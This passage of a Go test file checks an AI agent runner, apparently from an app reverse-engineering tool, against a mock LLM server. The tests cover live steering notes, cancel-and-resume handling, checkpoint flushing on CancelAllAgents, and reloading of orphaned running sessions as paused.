			"choices": []map[string]any{{"message": map[string]any{"role": "assistant", "content": content}}},
		})
	}))
	attach(mgr.client)

	if _, err := mgr.UpsertProfile(ProviderConfig{
		ID:       "p-steer",
		Name:     "Steer",
		Provider: ProviderOpenAICompat,
		BaseURL:  baseURL + "/v1",
		APIKey:   "sk-steer-test-123456",
		Model:    "gpt-4.1",
		Enabled:  true,
	}); err != nil {
		t.Fatalf("UpsertProfile: %v", err)
	}
	_ = mgr.SetActiveProfile("p-steer")

	tools := []AgentToolSpec{{Name: "wait_tool", Description: "Waits for steering"}}
	execTool := func(ctx context.Context, call AgentToolCall) (string, error) {
		close(inTool)
		<-releaseTool
		return "done", nil
	}

	var steerEventCount atomic.Int32
	doneCh := make(chan *AgentSession, 1)
	go func() {
		s, runErr := mgr.RunAgent(context.Background(), AgentRunRequest{
			CaseID:   "case-agent-steer",
			Goal:     "Find crypto key",
			Mode:     AgentModeAuto,
			MaxSteps: 5,
		}, tools, execTool, func(ev AgentEvent) {
			if ev.Phase == AgentEventSteeringInjected {
				steerEventCount.Add(1)
			}
		})
		if runErr != nil {
			t.Errorf("RunAgent error: %v", runErr)
		}
		doneCh <- s
	}()

	select {
	case <-inTool:
	case <-time.After(3 * time.Second):
		t.Fatal("timed out waiting for tool execution")
	}

	if !mgr.SteerAgent("case-agent-steer", "Focus on AES-CBC IV at 0x9900") {
		t.Fatal("expected SteerAgent to return true for active run")
	}
	close(releaseTool)

	var sess *AgentSession
	select {
	case sess = <-doneCh:
	case <-time.After(3 * time.Second):
		t.Fatal("timed out waiting for steered agent to finish")
	}

	if !sawLiveSteering.Load() {
		t.Fatal("expected live steering guidance to be injected into next LLM turn")
	}
	if steerEventCount.Load() < 1 {
		t.Fatal("expected AgentEventSteeringInjected event")
	}
	if len(sess.SteeringHistory) != 1 || !sess.SteeringHistory[0].Applied {
		t.Fatalf("expected SteeringHistory[0].Applied=true, got %+v", sess.SteeringHistory)
	}

	// Also verify paused/idle persisted session steering appends cleanly for next resume.
	if !mgr.SteerAgent("case-agent-steer", "Queued note for next resume") {
		t.Fatal("expected SteerAgent to persist note on completed/idle session")
	}
	reloaded, err := mgr.GetAgentSession("case-agent-steer")
	if err != nil {
		t.Fatalf("GetAgentSession: %v", err)
	}
	if len(reloaded.SteeringHistory) != 2 || reloaded.SteeringHistory[1].Applied {
		t.Fatalf("expected 2nd steering note unapplied on disk, got %+v", reloaded.SteeringHistory)
	}
}

func TestAgentLiveSteeringPreservedOnCancelAndConsumedOnResume(t *testing.T) {
	capDir := t.TempDir()
	mgr, err := NewManager(capDir)
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}

	inTool := make(chan struct{})
	var calls atomic.Int32
	var sawSteeringOnResume atomic.Bool

	baseURL, attach := startLocalHTTPTestServer(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			Messages []struct {
				Role    string `json:"role"`
				Content string `json:"content"`
			} `json:"messages"`
		}
		_ = json.NewDecoder(r.Body).Decode(&body)
		for _, m := range body.Messages {
			if m.Role == "user" && strings.Contains(m.Content, "Must survive cancel and apply on resume") {
				sawSteeringOnResume.Store(true)
			}
		}

		n := calls.Add(1)
		w.Header().Set("Content-Type", "application/json")
		var content string
		if n == 1 {
			content = mustJSON(t, map[string]any{
				"thought": "Start blocking tool",
				"plan":    "Run cancelable_tool",
				"action":  "tool",
				"tool":    "cancelable_tool",
			})
		} else {
			content = mustJSON(t, map[string]any{
				"thought": "Consumed preserved steering on resume",
				"plan":    "Finish",
				"action":  "finish",
				"summary": "Resumed with preserved steering.",
			})
		}
		_ = json.NewEncoder(w).Encode(map[string]any{
			"choices": []map[string]any{{"message": map[string]any{"role": "assistant", "content": content}}},
		})
	}))
	attach(mgr.client)

	if _, err := mgr.UpsertProfile(ProviderConfig{
		ID:       "p-steer-cancel",
		Name:     "SteerCancel",
		Provider: ProviderOpenAICompat,
		BaseURL:  baseURL + "/v1",
		APIKey:   "sk-steer-cancel-123456",
		Model:    "gpt-4.1",
		Enabled:  true,
	}); err != nil {
		t.Fatalf("UpsertProfile: %v", err)
	}
	_ = mgr.SetActiveProfile("p-steer-cancel")

	tools := []AgentToolSpec{{Name: "cancelable_tool", Description: "Waits until cancelled"}}
	execTool := func(ctx context.Context, call AgentToolCall) (string, error) {
		close(inTool)
		<-ctx.Done()
		return "", ctx.Err()
	}

	doneCh := make(chan *AgentSession, 1)
	go func() {
		s, runErr := mgr.RunAgent(context.Background(), AgentRunRequest{
			CaseID:   "case-agent-steer-cancel",
			Goal:     "Preserve live steering across cancel",
			Mode:     AgentModeAuto,
			MaxSteps: 5,
		}, tools, execTool, nil)
		if runErr != nil {
			t.Errorf("RunAgent error: %v", runErr)
		}
		doneCh <- s
	}()

	select {
	case <-inTool:
	case <-time.After(3 * time.Second):
		t.Fatal("timed out waiting for tool execution")
	}

	if !mgr.SteerAgent("case-agent-steer-cancel", "Must survive cancel and apply on resume") {
		t.Fatal("expected SteerAgent to return true for active run")
	}
	if !mgr.CancelAgent("case-agent-steer-cancel") {
		t.Fatal("expected CancelAgent to cancel active run")
	}

	var paused *AgentSession
	select {
	case paused = <-doneCh:
	case <-time.After(3 * time.Second):
		t.Fatal("timed out waiting for cancelled run to pause")
	}
	if paused.Status != AgentStatusPaused {
		t.Fatalf("Status = %q, want paused", paused.Status)
	}
	if len(paused.SteeringHistory) != 1 || paused.SteeringHistory[0].Applied {
		t.Fatalf("expected unconsumed steering note preserved with Applied=false, got %+v", paused.SteeringHistory)
	}

	// Reload from disk and verify note was persisted cleanly.
	fromDisk, err := mgr.GetAgentSession("case-agent-steer-cancel")
	if err != nil {
		t.Fatalf("GetAgentSession: %v", err)
	}
	if len(fromDisk.SteeringHistory) != 1 || fromDisk.SteeringHistory[0].Applied ||
		fromDisk.SteeringHistory[0].Message != "Must survive cancel and apply on resume" {
		t.Fatalf("expected preserved steering note on disk, got %+v", fromDisk.SteeringHistory)
	}

	// Resume session -> steering note must be injected and marked Applied=true!
	resumed, err := mgr.RunAgent(context.Background(), AgentRunRequest{
		CaseID:   "case-agent-steer-cancel",
		Mode:     AgentModeAuto,
		MaxSteps: 5,
		Resume:   true,
	}, tools, execTool, nil)
	if err != nil {
		t.Fatalf("RunAgent(resume): %v", err)
	}
	if !sawSteeringOnResume.Load() {
		t.Fatal("expected preserved steering note to be injected on resumed turn")
	}
	if len(resumed.SteeringHistory) != 1 || !resumed.SteeringHistory[0].Applied {
		t.Fatalf("expected steering note Applied=true after resume, got %+v", resumed.SteeringHistory)
	}
}

func TestAgentCancelAllFlushesPausedCheckpoint(t *testing.T) {
	capDir := t.TempDir()
	store, err := NewConfigStore(capDir)
	if err != nil {
		t.Fatalf("NewConfigStore: %v", err)
	}

	const caseID = "case-agent-cancelall-ckpt"
	const steeringMsg = "Check libsign.so JNI_OnLoad salt before finishing"

	step3Entered := make(chan struct{})
	var step3Once sync.Once
	allowUnwind := make(chan struct{})
	var allowUnwindOnce sync.Once
	t.Cleanup(func() {
		allowUnwindOnce.Do(func() { close(allowUnwind) })
	})

	var llmCalls atomic.Int32
	var resumedSawSteering atomic.Bool
	var resumedSawPriorSteps atomic.Bool

	baseURL, attach := startLocalHTTPTestServer(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			Messages []struct {
				Role    string `json:"role"`
				Content string `json:"content"`
			} `json:"messages"`
		}
		_ = json.NewDecoder(r.Body).Decode(&body)
		userPrompt := ""
		for _, m := range body.Messages {
			if m.Role == "user" {
				userPrompt += m.Content + "\n"
			}
		}

		turn := llmCalls.Add(1)
		switch turn {
		case 1:
			writeOpenAIMockResp(w, mustJSON(t, map[string]any{
				"thought": "Step 1: inspect exports",
				"plan":    "Run inspect_elf",
				"action":  "tool",
				"tool":    "inspect_elf",
				"args":    map[string]any{"lib": "libsign.so"},
			}), "", 110, 40)
		case 2:
			writeOpenAIMockResp(w, mustJSON(t, map[string]any{
				"thought": "Step 2: dump strings",
				"plan":    "Run dump_strings",
				"action":  "tool",
				"tool":    "dump_strings",
				"args":    map[string]any{"lib": "libsign.so"},
			}), "", 120, 45)
		case 3:
			// Block mid-LLM-turn while simulating abrupt Cmd+Q shutdown.
			step3Once.Do(func() { close(step3Entered) })
			select {
			case <-r.Context().Done():
			case <-allowUnwind:
			case <-time.After(5 * time.Second):
			}
		default:
			if strings.Contains(userPrompt, steeringMsg) {
				resumedSawSteering.Store(true)
			}
			if strings.Contains(userPrompt, "inspect_elf") && strings.Contains(userPrompt, "dump_strings") {
				resumedSawPriorSteps.Store(true)
			}
			writeOpenAIMockResp(w, mustJSON(t, map[string]any{
				"thought": "Resumed cleanly from CancelAllAgents checkpoint",
				"plan":    "Finish analysis",
				"action":  "finish",
				"summary": "Recovered JNI_OnLoad salt after crash resume.",
			}), "", 90, 35)
		}
	}))

	if _, err := store.UpsertProfile(ProviderConfig{
		ID:       "p-agent-ckpt",
		Name:     "AgentCkpt",
		Provider: ProviderOpenAICompat,
		BaseURL:  baseURL + "/v1",
		APIKey:   "sk-agent-ckpt-123456",
		Model:    "gpt-4.1",
		Enabled:  true,
	}); err != nil {
		t.Fatalf("UpsertProfile: %v", err)
	}
	_ = store.SetActiveProfile("p-agent-ckpt")

	client := NewClient()
	attach(client)
	agentDir := filepath.Join(capDir, "ai-agent")
	runner := NewAgentRunner(store, client, agentDir)

	tools := []AgentToolSpec{
		{Name: "inspect_elf", Description: "Inspect ELF exports"},
		{Name: "dump_strings", Description: "Dump native strings"},
	}
	execTool := func(ctx context.Context, call AgentToolCall) (string, error) {
		return "output:" + call.Tool, nil
	}

	runDone := make(chan struct{})
	go func() {
		defer close(runDone)
		_, _ = runner.RunAgent(context.Background(), AgentRunRequest{
			CaseID:   caseID,
			Goal:     "Recover signing salt from libsign.so",
			Mode:     AgentModeAuto,
			MaxSteps: 8,
		}, tools, execTool, nil)
	}()

	select {
	case <-step3Entered:
	case <-time.After(5 * time.Second):
		t.Fatal("timed out waiting for agent to enter step 3 LLM turn")
	}

	// SteerAgent on an active run updates memory + steering queue without writing disk;
	// CancelAllAgents MUST synchronously flush this note + paused status to disk!
	if !runner.SteerAgent(caseID, steeringMsg) {
		t.Fatal("expected SteerAgent to return true for active run")
	}

	// Remove the prior disk file right before CancelAllAgents to prove synchronous flush.
	sessPath, err := runner.sessionFilePath(caseID)
	if err != nil {
		t.Fatalf("sessionFilePath: %v", err)
	}
	if err := os.Remove(sessPath); err != nil {
		t.Fatalf("remove prior agent session file: %v", err)
	}

	runner.CancelAllAgents()

	// Immediately load from a brand-new AgentRunner pointing to the same agentDir.
	client2 := NewClient()
	attach(client2)
	freshRunner := NewAgentRunner(store, client2, agentDir)

	reloaded, err := freshRunner.GetAgentSession(caseID)
	if err != nil {
		t.Fatalf("freshRunner.GetAgentSession failed: %v", err)
	}
	if reloaded.Status != AgentStatusPaused {
		t.Fatalf("reloaded.Status = %q, want %q", reloaded.Status, AgentStatusPaused)
	}
	if len(reloaded.Steps) != 2 {
		t.Fatalf("reloaded.Steps len = %d, want 2", len(reloaded.Steps))
	}
	for i, st := range reloaded.Steps {
		if !st.Cached {
			t.Errorf("reloaded.Steps[%d].Cached = false, want true", i)
		}
	}
	if reloaded.TotalPromptTokens != 230 || reloaded.TotalCompletionTokens != 85 {
		t.Fatalf("reloaded tokens = (%d, %d), want (230, 85)", reloaded.TotalPromptTokens, reloaded.TotalCompletionTokens)
	}
	if len(reloaded.SteeringHistory) != 1 || reloaded.SteeringHistory[0].Message != steeringMsg || reloaded.SteeringHistory[0].Applied {
		t.Fatalf("expected unapplied steering note flushed by CancelAllAgents, got %+v", reloaded.SteeringHistory)
	}

	// Wait for cancelled goroutine unwind and confirm checkpoint remains clean.
	allowUnwindOnce.Do(func() { close(allowUnwind) })
	select {
	case <-runDone:
	case <-time.After(3 * time.Second):
		t.Fatal("timed out waiting for cancelled RunAgent goroutine")
	}

	// Resume on freshRunner and verify prior steps + steering note are consumed cleanly.
	resumed, err := freshRunner.RunAgent(context.Background(), AgentRunRequest{
		CaseID:   caseID,
		Mode:     AgentModeAuto,
		MaxSteps: 8,
		Resume:   true,
	}, tools, execTool, nil)
	if err != nil {
		t.Fatalf("freshRunner.RunAgent(Resume=true): %v", err)
	}
	if resumed.Status != AgentStatusCompleted {
		t.Fatalf("resumed.Status = %q, want %q", resumed.Status, AgentStatusCompleted)
	}
	if !resumedSawPriorSteps.Load() {
		t.Error("expected resumed single-agent prompt to contain prior 2 steps")
	}
	if !resumedSawSteering.Load() {
		t.Error("expected resumed single-agent prompt to receive preserved steering note")
	}
	if len(resumed.SteeringHistory) != 1 || !resumed.SteeringHistory[0].Applied {
		t.Fatalf("expected steering note Applied=true after resume, got %+v", resumed.SteeringHistory)
	}
}

func TestAgentCancelAllHardCrashRunningFileReloadsAsPaused(t *testing.T) {
	capDir := t.TempDir()
	store, err := NewConfigStore(capDir)
	if err != nil {
		t.Fatalf("NewConfigStore: %v", err)
	}
	agentDir := filepath.Join(capDir, "ai-agent")
	if err := os.MkdirAll(agentDir, 0o700); err != nil {
		t.Fatalf("MkdirAll: %v", err)
	}

	const caseID = "case-agent-sigkill-orphan"
	orphan := &AgentSession{
		CaseID:   caseID,
		Goal:     "Analyze APK before SIGKILL",
		Mode:     AgentModeAuto,
		Status:   AgentStatusRunning, // Left on disk by hard SIGKILL / power loss
		MaxSteps: 10,
		WorkingMemory: &WorkingMemory{
			CompactedUpToStep: 1,
			Summary:           "Found target JNI function",
		},
		SteeringHistory: []SwarmSteeringNote{
			{
				ID:        "steer-orphan-1",
				Message:   "Inspect native MD5 routine next",
				Applied:   false,
				Timestamp: time.Now().UTC().Format(time.RFC3339Nano),
			},
		},
		Steps: []AgentStep{
			{Index: 1, Status: "done", Tool: "inspect_apk", Output: "libsign.so found", DurationMs: 42},
			{Index: 2, Status: "done", Tool: "decompile_dex", Output: "ApiSigner.java", DurationMs: 65},
		},
		TotalPromptTokens:     300,
		TotalCompletionTokens: 120,
		CreatedAt:             time.Now().UTC().Add(-time.Minute).Format(time.RFC3339Nano),
		UpdatedAt:             time.Now().UTC().Format(time.RFC3339Nano),
	}

	runner := NewAgentRunner(store, NewClient(), agentDir)
	path, err := runner.sessionFilePath(caseID)
	if err != nil {
		t.Fatalf("sessionFilePath: %v", err)
	}
	raw, err := json.MarshalIndent(orphan, "", "  ")
	if err != nil {
		t.Fatalf("MarshalIndent: %v", err)
	}
	if err := writeFileAtomicPrivate(path, append(raw, '\n')); err != nil {
		t.Fatalf("writeFileAtomicPrivate: %v", err)
	}

	// Reload via GetAgentSession: orphaned "running" MUST normalize to "paused".
	got, err := runner.GetAgentSession(caseID)
	if err != nil {
		t.Fatalf("GetAgentSession: %v", err)
	}
	if got.Status != AgentStatusPaused {
		t.Fatalf("GetAgentSession status = %q, want %q for orphaned running file", got.Status, AgentStatusPaused)
	}
	if len(got.Steps) != 2 || !got.Steps[0].Cached || !got.Steps[1].Cached {
		t.Fatalf("expected 2 cached steps preserved, got %+v", got.Steps)
	}
	if got.TotalPromptTokens != 300 || got.TotalCompletionTokens != 120 {
		t.Fatalf("expected tokens (300, 120), got (%d, %d)", got.TotalPromptTokens, got.TotalCompletionTokens)
	}
	if got.WorkingMemory == nil || got.WorkingMemory.Summary != "Found target JNI function" {
		t.Fatalf("expected WorkingMemory preserved, got %+v", got.WorkingMemory)
	}
	if len(got.SteeringHistory) != 1 || got.SteeringHistory[0].Applied {
		t.Fatalf("expected unapplied steering note preserved, got %+v", got.SteeringHistory)
	}

	// Reload via ListAgentSessions: orphaned "running" MUST also normalize to "paused".
	listed, err := runner.ListAgentSessions()
	if err != nil {
		t.Fatalf("ListAgentSessions: %v", err)
	}
	if len(listed) != 1 || listed[0].CaseID != caseID || listed[0].Status != AgentStatusPaused {
		t.Fatalf("ListAgentSessions returned %+v, want single paused session for %q", listed, caseID)
	}
}
